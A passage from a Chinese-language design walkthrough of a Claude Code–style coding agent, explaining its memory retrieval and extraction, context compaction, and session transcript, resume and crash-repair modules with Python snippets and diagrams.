            创建子 AgentLoop，用技能指令作为 system_prompt     # 独立运行
    else:
            把技能指令注入当前对话                               # 直接生效
```

> inline： 技能指令直接注入当前对话。LLM 在下一轮就能看到这些指令，照做。适合轻量技能——比如"写代码注释"、"检查代码风格"。

>fork： 启动一个全新的子 AgentLoop，把技能指令作为它的 system_prompt。子 Agent 自己读文件、自己调工具、自己思考，最后把结果返回给主 Agent。适合重任务——比如"全量代码审查"、"跑一遍测试"。

>为什么要分？inline 会污染当前对话上下文——审查指令和用户的问题混在一起，LLM 可能搞混。fork 有独立的上下文，子 Agent 在审查代码时不干扰主 Agent 的正事。审查完了，主 Agent 只看到一句"发现 2 个问题"，干净

---

### 6. Memory — "帮我改 config.py 的端口" → 记忆检索注入 ⭐⭐⭐⭐⭐

**第 6 步：`loop.py` 每轮调 `_inject_memories()` → `recall.py` find_relevant() → LLM 从清单选相关记忆 → alreadySurfaced 去重 → `memory_age.py` 标时效 → 注入 system-reminder → 对话结束 `extractor.py` fork 子 Agent 自动提取新记忆**

> 一次对话 = 一个用户输入 → N 次 LLM 调用 → 结束。`_inject_memories` 在**每次 LLM 调用前**触发，不是在对话开始时触发一次。

所属文件：`memory/recall.py` — `MemoryRecall.find_relevant()` → `_select_relevant_names()` → `format_recall_result()`
        `memory/store.py` — `MemoryStore.load_all()` → `MemoryStore.save()`
        `memory/extractor.py` — `MemoryExtractor.extract()`

`_inject_memories()` 在每轮 LLM 调用前执行。`find_relevant()` 先调 `load_all()` 扫描 memory/*.md，构建 name+description 清单，调 LLM（小 token）从清单选出最相关的 3-5 条。`already_surfaced` 集合确保同一对话中已展示的记忆不重复出现。`format_recall_result()` 对每条记忆调 `memory_age()` 标时效（今天/昨天/N天前）。对话结束后 `MemoryExtractor.extract()` fork 子 Agent 分析完整对话，自动写新 .md 到 memory/ 目录。

---

#### 核心设计决策：向量检索优先 + LLM 直选降级

长期记忆用 **Milvus 向量检索**（BGE-M3 稠密 + BM25 稀疏混合检索），连不上 Milvus 时降级回 **LLM 直选**。

```
检索流程（每轮 LLM 调用前）:
  find_relevant(query)
    │
    ├─ ① 优先向量检索（Milvus）
    │     query → BGE-M3 embed → Milvus 混合检索 → top-k 相关记忆
    │     ✓ 语义相似 + 关键词匹配，可扩展到万级
    │
    └─ ② 降级 LLM 直选（Milvus 未连接时）
          所有记忆 name+description → 发给 LLM → LLM 挑最相关
          ✓ 零额外依赖，但记忆量到几千条时 prompt 太长
```

| | 向量检索（Milvus，主路径） | LLM 直选（降级） |
|---|---|---|
| **基础设施** | embedding 模型 + Milvus | 零（文件系统） |
| **规模** | 万级以上 | ~500 条（prompt 限制） |
| **精度** | 语义相似 + 关键词匹配 | LLM 直接判断 |
| **触发条件** | Milvus 已连接 | Milvus 未连接（降级） |

> **一句话：** 升级后默认走向量检索（解决 LLM 直选在记忆量大时的 prompt 长度瓶颈），但保留 LLM 直选作为 Milvus 不可用时的降级路径——文件兜底 + 向量检索 + LLM 直选三层，任何一层挂了都能继续工作。

---

#### 记忆存储结构：一个文件 = 一条记忆

```
memory/
├── MEMORY.md                ← 索引文件（所有记忆的一行摘要）
├── user-role.md             ← 单条记忆（YAML frontmatter + markdown body）
├── feedback-no-mocks.md
├── project-deadline.md
└── reference-dashboard.md
```

**每条记忆格式**（[memory/types.py](memory/types.py)）：

```markdown
---
name: user-role
description: User is a senior backend engineer who prefers Python over JS
type: user
---

The user is a senior backend engineer with 10 years of experience.
Prefers Python over JavaScript for new projects.
**Why:** Helps prioritize language choices and explanation depth.
**How to apply:** Default to Python examples; skip basic Python explanations.
```

**四种记忆类型：**

| 类型 | 含义 | 示例 |
|------|------|------|
| `user` | 用户角色、偏好、技能水平 | "用户是 Python 后端，熟悉 Django" |
| `feedback` | 用户给予的行为纠正/确认 | "用户要求注释写中文，代码保持英文" |
| `project` | 项目目标、约束、决策 | "deadline 7月15日，不上 Redis" |
| `reference` | 外部资源指针 | "CI 仪表盘: https://..." |

---

#### MEMORY.md 索引：先加载目录，再按需读文件

[memory/store.py](memory/store.py) — `MEMORY.md` 就是所有记忆的"目录"：

```
- [user-role](user-role.md) — User is a senior backend engineer who prefers Python
- [feedback-no-mocks](feedback-no-mocks.md) — User prefers integration tests over mocks
- [project-deadline](project-deadline.md) — Q3 deadline is July 15, no new features after July 10
```

> **关键设计：** 启动时 `MEMORY.md` 作为 system prompt 的一部分注入（[prompt/builder.py](prompt/builder.py) `_load_memory_prompt()`），LLM 每次对话都能看到完整索引，知道"有哪些记忆可用"。记忆选择通过 `_inject_memories()` 每轮单独执行，选中的记忆全文以 `<system-reminder>` 注入。索引是"目录"，不替代检索——检索靠 Milvus 向量检索，降级 LLM 直选。

---

#### 组件分工

| 组件 | 干什么 | 触发时机 |
|------|--------|---------|
| store.py | 文件 CRUD + MEMORY.md 索引 + Milvus 写入/检索（带 fallback） | 记忆写入/读取时 |
| milvus_store.py | Milvus 混合检索（稠密 + 稀疏 RRF 融合） | 向量检索时 |
| embedding.py | BGE-M3 稠密向量 + BM25 稀疏向量 | 记忆写入 Milvus / 查询时 |
| recall.py | 向量检索优先 + LLM 直选降级 + alreadySurfaced 去重 | 每次 LLM 调用前 |
| memory_age.py | 计算时效标记（"3 days ago"） | 记忆被注入系统提示时 |
| extractor.py | 对话结束后自动提取新记忆 + 同步 Milvus | 每次对话结束后 |

---

#### 第 1 步：loop.py 每轮 LLM 调用前检索记忆

[agent/loop.py](agent/loop.py) 的 `_inject_memories()`：

```python
# _run_loop() 每轮LLM调用前:
await self._inject_memories(context.messages, turn)

# _inject_memories():
relevant = await recall.find_relevant(
    query=latest_user_message, model_id=..., api_key=..., base_url=..., top_k=3
)
if relevant:
    reminder = recall.format_recall_result(relevant)
    messages.insert(0, {"role":"user", "content": f"<system-reminder>
{reminder}
</system-reminder>"})
```

> `_inject_memories` 从消息列表里取最新一条 user 消息作为 query（"帮我改 config.py 的端口"），传给 `find_relevant` 调 LLM 选。每轮都跑——alreadySurfaced 过滤掉前面轮次已注入过的记忆。

---

#### 第 2 步：recall.py — 向量检索优先 + LLM 直选降级

[memory/recall.py](memory/recall.py) — `find_relevant()`：

```python
async def find_relevant(self, query, model_id, api_key, base_url, top_k=5):
    # ━━━ 路径 1：向量检索（Milvus）━━━
    vector_results = self.store.search_vector(query, top_k=top_k)
    if vector_results:
        fresh = [m for m in vector_results if m.name not in self._already_surfaced]
        if fresh:
            for m in fresh:
                self._already_surfaced.add(m.name)
            return fresh[:top_k]

    # ━━━ 路径 2：降级 LLM 直选（Milvus 未连接）━━━
    memories = self.store.load_all()          # 读所有 .md 文件
    if self._already_surfaced:
        memories = [m for m in memories if m.name not in self._already_surfaced]

    # 构建 manifest（只传 name + description 给 LLM）
    manifest = "\n".join(f"- {m.name}: {m.description}" for m in memories)
    response = await client.messages.create(   # 调 LLM 选
        system="选出最相关的记忆（最多5条）。不确定就不要选。",
        messages=[{"role":"user", "content": f"Query: {query}\n\n{manifest}"}],
    )
    selected = json.loads(response_text)["selected_memories"]
    result = [m for m in memories if m.name in selected][:top_k]

    for m in result:
        self._already_surfaced.add(m.name)
    return result
```

> **两条路径：** Milvus 连上了走向量检索（`search_vector` 内部调 `milvus_store.hybrid_retrieve` 混合检索）；连不上时降级回原来的 LLM 直选。`already_surfaced` 用 `name` 做去重（向量检索返回的 Memory 没有 file_path，只有 name）。

**选择记忆的 System Prompt**（[memory/recall.py:25-31](memory/recall.py#L25-L31)）：

```
You are selecting memories that will be useful to Claude Code as it
processes a user's query. Return a list of filenames for the memories
that will clearly be useful (up to 5).

- If you are unsure, do not include it. Be selective and discerning.
- If no memories would clearly be useful, return an empty list.
- Do not select usage reference or API docs for recently-used tools
  (Claude Code is already exercising them). DO select warnings,
  gotchas, or known issues about those tools.
```

> **设计要点：**
> - "Be selective and discerning" — 宁愿漏选，不要多选（无关记忆浪费 context window）
> - 最近用过的工具的 API 文档不要选——Agent 刚才在对话中已经正确调用了这个工具 → 说明它不需要这个工具的用法文档；但工具的坑/警告要选——正在用的时候最需要

**already_surfaced 去重机制：**

[memory/recall.py:43](memory/recall.py#L43-L47)：

```python
self._already_surfaced: set[str] = set()  # 存已注入记忆的文件路径
```

每轮 `find_relevant()` 过滤已展示过的 → LLM 从剩余记忆中选择 → 选中的立即 `add` 到集合。对话结束时 `AgentLoop.run()` return 前调 `clear_surfaced()` 清空，下次对话重新开始。

```
一次对话 = 用户说一句话，Agent 可能需要 N 轮工具调用才完成

第 1 轮 LLM 调用前:
  find_relevant("帮我改 config.py 的端口")
    → _already_surfaced 是空的 {}
    → LLM 从清单中选出 ["project-architecture", "config-port"]
    → 注入 2 条记忆到 system-reminder
    → _already_surfaced 变成 {".../project-architecture.md", ".../config-port.md"}

第 2 轮 LLM 调用前:
  find_relevant("帮我改 config.py 的端口")    ← 同一个 query
    → 过滤: 2 条已展示的都跳过
    → LLM 只能从剩余记忆中选择 ["python-style-guide"]
    → 注入 1 条新记忆
    → _already_surfaced 变成 {...3 条...}

第 3 轮 LLM 调用前:
  find_relevant("帮我改 config.py 的端口")
    → 过滤: 3 条全部跳过 → 没有新记忆了
    → 不注入任何 system-reminder
```

> **关键效果：** 同一次对话内，每条记忆最多出现一次。Agent 每轮拿到的 system-reminder 都是本轮之前没见过的记忆，不会因为重复信息浪费 attention。

---

#### 第 3 步：注入时附带时效标记

[memory/memory_age.py](memory/memory_age.py)：

```python
def memory_age(mtime_ms: float) -> str:
    days = int((now_ms - mtime_ms) / 86400000)
    if days == 0: return "today"
    elif days == 1: return "yesterday"
    else: return f"{days} days ago"

def memory_freshness_text(mtime_ms: float) -> str:
    days = memory_age_days(mtime_ms)
    if days > 1:
        return "This memory was saved N days ago. Verify claims before acting."
    return ""
```

[memory/recall.py:format_recall_result](memory/recall.py#L235-L256)：

```python
def format_recall_result(self, memories):
    for m in memories:
        age_text = memory_age(os.path.getmtime(m.file_path) * 1000)
        lines.append(f"*Saved {age_text}*")  # → "Saved 3 days ago"
```

> LLM 看到的记忆现在是：
>
> ```
> ### project-architecture
> *项目架构*
> *Saved 3 days ago*
> 项目的端口号配置在 config.py 的 PORT 变量...
> ```
>
> 3 天前的记忆——LLM 知道"可能过时了，先验证再行动"。

---

#### 第 4 步：对话结束后自动提取新记忆

[memory/extractor.py](memory/extractor.py)：

```python
class MemoryExtractor:
    async def extract(self, tool_registry, config, conversation_text):
        sub_loop = AgentLoop(config, tool_registry)
        async for chunk in sub_loop.run(
            user_message=conversation_text,
            system_prompt=EXTRACTION_SYSTEM_PROMPT,  # 告诉子 Agent 怎么判断、怎么写
        ):
            all_output.append(chunk)
```

> 对话结束后启动一个子 Agent。它的 system prompt 详细说明了四种记忆类型的区别、什么不该存、文件格式怎么写。子 Agent 自己读对话内容、自己判断、自己写 `.md` 文件到 `memory/` 目录。

---

#### 整条链回顾

```
同一次对话内的 N 次 LLM 调用:

  第 1 次 LLM 调用:
    _inject_memories() → find_relevant()从消息列表里取最新一条 user 消息作为 query（"帮我改 config.py 的端口"），传给 `find_relevant` 调 LLM 选。 → 选 [project-architecture, user-background]
    → 注入 <system-reminder> → _already_surfaced 标记这两条
    
  第 2 次 LLM 调用:
    _inject_memories() → find_relevant() → 跳过已标记的 → 选 [deployment-guide]
    → 注入新的 → _already_surfaced 累加

  第 3 次 LLM 调用:
    _inject_memories() → 没有新记忆了 → 不注入

对话结束:
  extractor.py: 子 Agent 分析对话 → 写新 .md 到 memory/
  → 更新 MEMORY.md 索引

下次对话:
  _already_surfaced 清空 → 新记忆出现在候选列表中
```

---

#### Prompt 注入的两个层

| 层级 | 内容 | 注入时机 | 注入位置 |
|------|------|---------|---------|
| **启动时** | `MEMORY.md` 索引全文 + 记忆使用说明 | `PromptBuilder.build()` | system prompt 的 `_load_memory_prompt()` 段 |
| **每轮** | 选中的 1~3 条记忆全文 + 时效标记 | `_inject_memories()` | 作为 `<system-reminder>` 插入 messages[0] |

> **两层分工：** 启动时给 LLM 看到完整索引（"有哪些记忆可用"）；每轮只注入当前查询最相关的 1~3 条（"这次对话最可能用到什么"）。避免把所有记忆全文塞进每轮调用——浪费 context window。

---

#### 向量检索 vs LLM 直选（两条检索路径对比）

| 维度 | 向量检索（Milvus，主路径） | LLM 直选（降级路径） |
|------|---------------|----------------------|
| **基础设施** | embedding 模型 + Milvus | 零（文件系统） |
| **检索方式** | BGE-M3 稠密 + BM25 稀疏混合，RRF 融合 | LLM 读 manifest 直接挑 |
| **规模瓶颈** | 万级以上 | ~500 条（prompt 长度限制） |
| **精度** | 语义相似 + 关键词匹配 | LLM 直接判断 |
| **触发条件** | Milvus 已连接 | Milvus 未连接（降级） |

> **为什么保留两条路径？** 向量检索解决了 LLM 直选在记忆量大时的 prompt 长度瓶颈，但引入了外部依赖（Milvus + embedding 模型）。保留 LLM 直选作为降级，保证 Milvus 挂了、没网络、模型没下载时，记忆系统依然可用——文件兜底 + 向量检索 + LLM 直选三层，任何一层挂了都能继续工作。

---

### 7. Context Compression — 30 轮对话触发 AutoCompact ⭐⭐⭐⭐

**第 7 步：`loop.py` 每轮先调 `micro_compact.py` 清旧 tool_result → 估算 token → 超阈值时调 `compact.py` → `grouping.py` 按 API round 分组 → CompactManager 调 LLM 生成摘要 → 重建 messages = [摘要] + [最后 2 轮]**

所属文件：`compact/micro_compact.py` — `MicroCompact.compact()`
        `compact/compact.py` — `CompactManager.check_and_compact()` → `_do_compact()` → `_generate_summary()`
        `compact/grouping.py` — `group_messages_by_api_round()`
        `compact/compact_warning.py` — `should_warn_before_compact()`

两层压缩：MicroCompact（免费，不调 LLM）每轮清掉旧的 tool_result 内容只保留最近 5 条；AutoCompact（付费，调 LLM）在 token 超阈值时触发。`_do_compact()` 先调 `group_messages_by_api_round()` 按 assistant message.id 边界分组，确保不拆分 tool_use/tool_result 配对。然后送旧轮次给 LLM 生成结构化摘要，最后重建 messages 为 [摘要 summary] + [保留最后 2 组完整轮次]。支持 PTL 重试——如果摘要请求也超 token，丢弃更早的轮次重试（最多 3 次）。`compact_warning.py` 在接近阈值但未触发时提醒用户。

---

#### 第 1 步：每轮 LLM 调用前先跑 MicroCompact（免费）

[compact/micro_compact.py:51-119](compact/micro_compact.py#L51-L119)：

```python
def compact(self, messages):
    compactable_ids = self._collect_compactable_ids(messages)   # 收集工具调用的 id
    keep_ids = compactable_ids[-5:]         # 保留最近 5 个
    clear_ids = compactable_ids[:-5]        # 其余清除

    for msg in messages:
        for block in msg["content"]:
            if block["type"] == "tool_result" and block["tool_use_id"] in clear_ids:
                block["content"] = "[Old tool result content cleared]"  # 替换 body
```

> 只清 content，不清结构。LLM 还能看到"第 3 轮调过 Read"，但看不到当时读的内容了。需要的话可以重新读——原始文件还在磁盘上。

---

#### 第 2 步：AutoCompact — 检查 + 总结（同一个函数的两阶段）

[compact/compact.py:62-142](compact/compact.py#L62-L142)：

```python
async def check_and_compact(self, context, tool_registry):
    # 阶段 A: 检查是否超阈值
    estimated = self._estimate_tokens(context.messages)   # 字符总长 / 2
    threshold = 180000 * 0.8   # 144K

    if estimated < threshold:
        return context   # 没超，直接跳过 ← 大多数时候走这条路

    # 阶段 B: 超了，执行压缩
    return await self._do_compact(context, tool_registry)
```

```python
# _do_compact() 内部:
groups = group_messages_by_api_round(messages)   # 先按 API round 分组

keep = [msg for group in groups[-2:] for msg in group]           # 保留最后 2 组完整轮次
to_summarize = [msg for group in groups[:-2] for msg in group]   # 其余给 LLM 总结

summary = await self._generate_summary(to_summarize)  # 调 LLM
# LLM 返回: "1.用户请求: 修改config.py端口 2.技术概念: Flask 3.文件: config.py, app.py..."

context.messages = [
    {"role":"user", "content": f"[Earlier conversation summary]\n{summary}"},
] + keep
# 150K → ~20K，足够继续
```

> 两阶段是同一个操作：先检查要不要压缩，要就立刻执行。估算用 `字符总长 / 2`，不精确但够用。宁可提前压缩，不要溢出报错。

> 按 API round 分组后整组切，确保不会在 tool_use 和 tool_result 之间切一刀。分组逻辑见下文 AutoCompact 切分机制。

> **PTL 重试：** 如果连总结都放不下（LLM 返回 PROMPT_TOO_LONG），丢弃最前面 20% 的消息重试，最多 3 次。

> **和 Transcript 的关系：compress 不碰 transcript。** `_do_compact()` 只替换 `context.messages` 里的旧消息——那是给 LLM 看的上下文。transcript 的 JSONL 用追加模式，每条消息到达时立刻写一行到磁盘。compress 改不了已写入的内容，所以 `/resume` 拿到的是完整原始对话，不是摘要。

---

#### AutoCompact 切分机制 —— 按 API round 分组

AutoCompact 需要把消息切成"要总结的旧消息"和"保留的最近消息"两部分。如果按消息条数切（`messages[-6:]`），可能在 tool_use 和 tool_result 之间切一刀，API 遇到孤儿 tool_result 直接报错。

[compact/grouping.py](compact/grouping.py) 提供的 `group_messages_by_api_round()` 解决了这个问题——按 API round 分组后再切，整组删除不会拆散配对：

```python
# 扁平消息列表 → 按 assistant 消息边界分组
messages = [
    {"role": "user",      "content": "帮我修 bug"},       # 用户输入
    {"role": "assistant", "content": [...Read 调用...]},   # 第 1 轮 LLM 返回
    {"role": "user",      "content": [...Read 结果...]},   # 工具结果
    {"role": "assistant", "content": [...Edit 调用...]},   # 第 2 轮 LLM 返回
    {"role": "user",      "content": [...Edit 结果...]},   # 工具结果
    {"role": "assistant", "content": ["改好了"]},           # 第 3 轮 LLM 返回
groups = group_messages_by_api_round(messages)
 组 1: [assistant(Read调用),  user(Read结果)]
 组 2: [assistant(Edit调用),  user(Edit结果)]
 组 3: [assistant("改好了")]

# 保留最后 2 组，其余整组送给 LLM 总结
to_summarize = [msg for group in groups[:-2] for msg in group]  # 组 1
keep = [msg for group in groups[-2:] for msg in group]          # 组 2、组 3
```



> **预警：** `check_and_compact()` 在判断是否触发 compact 之前，还会检查 token 是否接近阈值（80%）。如果接近但还没到，打印一条预警让用户知道上下文快满了。刚完成压缩后自动抑制，避免连续多轮重复警告。实现在 [compact/compact_warning.py](compact/compact_warning.py)。

---

#### 完整压缩流水线

```
Agent Loop 每轮:
  │
  ├── 1. MicroCompact  → 保留最近 5 个工具结果，其余清除内容（免费）
  └── 2. AutoCompact   → token 超阈值？调 LLM 总结（付费）
```

### 8. Session/Dream — 对话记录、恢复、记忆整理 ⭐⭐⭐

**第 8 步：`transcript.py` 每轮 LLM 回复后双写（JSONL 文件 + Redis）→ `loop.py` 保存转录 → `resume.py` 用户 /resume 时从 Redis（降级 JSONL）恢复对话 + 提取 TodoWrite → `recovery.py` 修复孤儿 tool_use → `metadata.py` 管理 index.json → 启动时 `dream.py` 三道门检查 → fork 子 Agent 整理记忆**

所属文件：`session/transcript.py` — `TranscriptStore.save_transcript()` → `load_transcript()`
        `session/redis_store.py` — `RedisStore`（短期记忆 Redis 后端）
        `session/resume.py` — `SessionResume.resume()` → `_extract_last_todo_write()`
        `session/dream.py` — `DreamService.should_run()` → `acquire_lock()` → `run_dream()`
        `session/recovery.py` — `repair_transcript()`

`TranscriptStore` 双写存储——每次 assistant 回复和工具结果后，同时写 JSONL 文件 + Redis（连不上 Redis 静默降级回文件）。读时优先 Redis，降级 JSONL。`SessionResume.resume()` 从对话记录倒着扫提取最后一次 TodoWrite 状态和 agent 设置，调 `repair_transcript()` 修复崩溃导致的孤儿 tool_use。`DreamService` 启动时跑三道门（时间>=24h + session>=5 + 无锁），通过后 `acquire_lock()` 获取 PID 锁，fork 子 Agent 执行 4-phase dream。

> **核心设计：项目 = 工作目录。** session 按 `project_dir`（= working_dir）分组——你在哪个目录启动 mini-agent，session 就归到哪个目录，Redis 的 meta 里记录 `project_dir` 字段。`/resume` 只列当前目录的会话，换目录 = 换项目。这是对齐 cc-haha-main 的设计（`~/.claude/projects/<cwd>/` 按目录分 session）。

---

#### 五个组件的分工

| 组件 | 干什么 | 触发时机 |
|------|--------|---------|
| TranscriptStore | 双写对话记录：JSONL 文件 + Redis（读优先 Redis，降级文件） | 每次 assistant 回复后 + 每次工具结果后 |
| RedisStore | 短期记忆 Redis 后端（Upstash 云服务） | save/load 转录时 |
| SessionResume | `/resume` 列出当前项目会话 + 按编号/关键词恢复 + 提取 TodoWrite + agent 设置 | 用户输入 `/resume` 时 |
| DreamService | 分析历史对话写记忆 | 启动时三道门检查通过 |
| **repair_transcript** | **崩溃修复：给缺 tool_result 的 tool_use 补占位结果** | **resume 前自动调用** |
| **SessionMetadata** | **sessions/index.json 管理：标题、标签、工作目录、父子关系** | **新 session 开始时 + 每次保存转录时** |

> 新增组件用 **粗体** 标注。

---

#### 运行时文件路径统一：所有数据跟随项目目录



```
项目目录（working_dir）
├── memory/                    ← 记忆文件 + MEMORY.md + bm25_state.json
├── sessions/                  ← 会话元数据 index.json
├── .claude/
│   ├── mailbox/               ← Agent 通信
│   ├── teams/                 ← 团队配置
│   ├── worktrees/             ← 隔离区
│   └── tmp/                   ← 临时文件（tool_result/task输出/ps/mcp）
└── <sessionId>.jsonl          ← 会话转录
```



---

#### 第 1 步：每轮 LLM 调用后保存对话记录 + 元数据

[agent/loop.py:223-227](agent/loop.py#L223-L227) — assistant 回复后保存：

```python
# LLM 回复被加入 messages 后，立刻保存
context.messages.append({...assistant message...})

if self.transcript_store:
    self.transcript_store.save_transcript(context.messages, meta={"turn": turn})
```

> 每次 LLM 回复完就存一份——如果 Agent 在中途崩溃，至少前面的对话没丢。

[agent/loop.py:281-285](agent/loop.py#L281-L285) — 工具结果后保存：

```python
context.messages.extend(tool_results)

if self.transcript_store:
    self.transcript_store.save_transcript(context.messages, meta={...})
```

> 工具结果追加后也存。`save_transcript` 双写：JSONL 文件（项目根目录，文件名是 session ID）+ Redis（`session:{sid}:messages` 列表，Upstash 云服务）。读时优先 Redis，连不上降级读 JSONL 文件。

---

#### 第 2 步：启动时记录 Session 元数据

[agent/loop.py](agent/loop.py) — `run()` 入口处：

```python
if self.session_metadata:
    self.session_metadata.upsert(
        self.transcript_store.session_id,
        work_dir=self.config.working_dir,
        title=user_message[:100],
    )
```

> 每次运行 `main.py`（新的 session_id）首次 `run()` 时在 `sessions/index.json` 中建一条记录。同一进程内的后续对话（`run()`）只更新 `last_active_at`，不新建记录。记录包含：工作目录、标题（取第一条消息前 100 字）、创建时间和最后活跃时间。

**index.json 结构：**

```json
{
  "sessions": {
    "a1b2c3d4": {
      "work_dir": "/home/me/project-x",
      "title": "修登录页 bug",
      "tags": ["bug-fix", "frontend"],
      "created_at": "2026-07-01T10:00:00",
      "last_active_at": "2026-07-01T14:30:00",
      "message_count": 42,
      "parent_session_id": null,
      "branch_point": null
    }
  }
}
```
sessions/
├── index.json              ← SessionMetadata 管理（"目录卡片"）
├── a1b2c3d4e5f6.jsonl      ← TranscriptStore 管理（"正文"）
├── a1b2c3d4e5f6/           ← 子 Agent 会话单独存储
│   └── subagents/
└── f6e5d4c3b2a1.jsonl

---

#### 第 3 步：/resume 列出当前项目的会话 + 按编号/关键词恢复

**核心设计：项目 = 工作目录。** session 按 `project_dir`（= working_dir）分组——你在哪个目录启动 mini-agent，session 就归到哪个目录。`/resume` 只列出**当前目录**的会话，换目录就是换项目。

[main.py](main.py) — `_handle_resume()` 处理：

```
> /resume                          → 列出当前项目的会话（按时间倒序）

可恢复的对话（当前项目，按时间倒序）:
--------------------------------------------------------------------------
  [1] 研究向量数据库   2026-08-19 23:36  3 条消息
  [2] 修登录bug       2026-08-18 10:00  12 条消息
--------------------------------------------------------------------------
输入 /resume <编号> 恢复，如 /resume 1；或 /resume <关键词> 搜索

> /resume 1          → 恢复第 1 个
> /resume 向量        → 模糊匹配"向量"，恢复第一个匹配的
```

```python
def _handle_resume(user_input, session_resume):
    sessions = session_resume.list_sessions()   # 已按 project_dir 过滤

    if "/resume" == user_input:                 # 无参数 → 列出列表
        打印编号 + goal + 时间 + 消息数
        return

    target = 参数部分
    if target.isdigit():                        # 数字 → 按编号
        sid = sessions[int(target) - 1]["id"]
    else:                                       # 关键词 → 模糊匹配 goal
        sid = [s for s in sessions if target in s["goal"]][0]["id"]

    result = session_resume.resume(sid)          # 内部自动 repair + 提取状态
```

> `/resume` 做三件事：**① 修复崩溃损伤** → **② 恢复任务进度** → **③ 恢复 agent 设置**。

**① 修复崩溃损伤**（[session/recovery.py](session/recovery.py)）——`resume()` 内部自动调用：

```python
def repair_transcript(messages):
    # 找有 tool_use 但没有 tool_result 的"孤儿"ID
    orphaned = tool_use_ids - tool_result_ids
    if orphaned:
        # 给每个孤儿补一个占位 tool_result，API 才不会报 400 错误
        messages.append({"role": "user", "content": [
            {"type": "tool_result", "tool_use_id": tid,
             "content": "[已中断 —— 会话在上次运行时被中止]",
             "is_error": True}
            for tid in orphaned
        ]})
```

> Ctrl-C 后最常见的崩溃：tool_use 发出去了但 tool_result 没写回来。API 缺结果直接 400。补占位结果，让 resume 能跑。

**② 恢复任务进度**（[session/resume.py](session/resume.py) `_extract_last_todo_write()`）：

对话中 LLM 用 TodoWrite 工具维护任务清单（"改 config → 已完成 / 加日志 → 进行中 / 跑测试 → 待处理"）。每次调 TodoWrite 时，`input.todos` 被存入 transcript。resume 时从 JSONL **倒着扫**，找到最后一次 TodoWrite 调用，提取 `todos` 列表展示给用户：

```python
def _extract_last_todo_write(messages):
    for i in range(len(messages) - 1, -1, -1):      # 倒着扫
        msg = messages[i]
        for block in msg.get("content", []):
            if block.get("name") == "TodoWrite":      # 找到了
                return block.get("input", {}).get("todos", [])
    return []
```

```
/resume 后终端显示:
  [completed]   修改 config.py 端口
  [in_progress] 添加请求日志
  [pending]     跑单元测试
  ← 用户一眼就知道上次做到哪了，不需要问"刚才我们在干嘛来着"
```
.tasks/ = 存放多 Agent 任务池，多 Agent 场景下，Lead 投放一堆任务，Worker 自主抢任务并行执行
---

#### 第 4 步：main.py 启动时检查 DreamService

[main.py:208-212](main.py#L208-L212)：

```python
if dream_service.should_run():
    dream_result = await dream_service.run_dream()
```

> 启动时如果三道门全过（24 小时 + 2 个新 session + 无并发），就创建一个子 Agent，让它分析 transcript JSONL，提取值得记住的信息写入 memory/ 目录。

---

#### 完整数据流（追加模式 + 崩溃恢复 + 元数据）

```
对话进行中:
  loop.py: run() 入口 → session_metadata.upsert() → sessions/index.json 记录元数据
  loop.py: 用户消息 → save_transcript() → a1b2c3.jsonl 追加1行
  loop.py: LLM 回复  → save_transcript() → a1b2c3.jsonl 追加1行（旧行原样保留）
  loop.py: 工具结果  → save_transcript() → a1b2c3.jsonl 再追加1行
  ...
  loop.py: AutoCompact → context.messages 缩短了，但 _last_saved_count=20
           save_transcript() → 没有新行，不写（旧20行原样保留）

对话结束后:
  main.py 启动 → DreamService.should_run()
    → 读 JSONL 找历史对话 → 拿到完整的原始20条消息（不受compact影响）
    → 子 Agent 分析 → 写 memory/ 目录

用户 /resume:
  SessionResume.get_latest()
    → 扫描 JSONL 文件 → 按修改时间排序 → 取最新的
    → repair_transcript() → 补缺 tool_result，修复崩溃损伤  ← 新增
    → _extract_last_todo_write() → 恢复任务进度              ← 新增
    → _extract_agent_setting() → 恢复 agent type + model     ← 新增
    → 读内容 → 拿到完整原始对话（不是摘要）→ 重建上下文

用户想管理 session:
  SessionMetadata.list_sessions(tag="bug-fix")  → index.json 过滤查询
  SessionMetadata.set_title("a1b2c3", "新标题") → 重命名
  SessionMetadata.add_tag("a1b2c3", "important") → 加标签
```

---

#### 崩溃修复 — 孤儿 tool_use 的自动修复

[session/recovery.py](session/recovery.py) — 两个函数，处理对话记录中的结构损伤。

**`repair_transcript()` — 补缺 tool_result：**

当 Agent 在工具执行中崩溃（进程被 kill、API 超时…），transcript 中会出现"孤儿 tool_use"——assistant 调了工具，但 tool_result 没来得及写进 JSONL。下次 resume 时，消息列表里就会出现 `tool_use` 后面没有对应的 `tool_result`，API 会拒绝这种消息序列。

```python
def repair_transcript(messages: List[dict]) -> List[dict]:
    repaired = []
    pending_tool_uses = {}   # tool_use_id → tool_use block

    for msg in messages:
        content = msg.get("content", [])
        if isinstance(content, list):
            for block in content:
                if block.get("type") == "tool_use":
                    pending_tool_uses[block["id"]] = block
                elif block.get("type") == "tool_result":
                    pending_tool_uses.pop(block.get("tool_use_id", ""), None)

        repaired.append(msg)

    # 所有没配对的 tool_use → 补占位 tool_result
    for tool_id in pending_tool_uses:
        repaired.append({
            "role": "user",
            "content": [{
                "type": "tool_result",
                "tool_use_id": tool_id,
                "content": "[Tool execution interrupted — result not recorded]",
                "is_error": True,
            }],
        })

    return repaired
```

> 核心思想：**宁可补一个"不知道结果"的占位消息，也不能让 tool_use 孤零零地留在消息列表里。** Anthropic API 要求每个 tool_use 都有对应的 tool_result，缺一个就报错。resume 时 `repair_transcript()` 自动跑，用户无感知。

**`check_resume_consistency()` — 诊断残留问题：**

```python
def check_resume_consistency(messages: List[dict]) -> List[str]:
    issues = []
    # 检查: 连续两个 assistant 消息（中间缺 tool_result）
    # 检查: 空 content 的 assistant 消息
    # 检查: tool_result 引用了不存在的 tool_use_id
    return issues
```

> `repair_transcript` 修结构，`check_resume_consistency` 报问题。前者在 resume 时自动调用，后者在 resume 后输出警告到 stderr。

---

#### SessionMetadata — 会话元数据的 index.json

[session/metadata.py](session/metadata.py) — 给 session 打标签、设标题、按条件查询。

```python
class SessionMetadata:
    def upsert(self, session_id, work_dir, title):
        # 写/更新 sessions/index.json 中的一行
    def list_sessions(self, tag=None, work_dir=None):
        # 从 index.json 过滤
    def set_title(self, session_id, title): ...
    def add_tag(self, session_id, tag): ...
```

```
index.json 结构:
{
  "a1b2c3": {"title": "修 config.py bug", "work_dir": "/project",
              "tags": ["bug-fix"], "created": "2026-07-19T10:00:00"},
  "d4e5f6": {"title": "加日志功能", "work_dir": "/project",
              "tags": ["feature"], "created": "2026-07-19T11:00:00"}
}
```

> index.json 不是 transcript 本身，是 transcript 的**目录**。类似于书的目录页——不存正文，只存标题+标签+时间，方便按条件筛选和 `/resume` 快速定位。

---

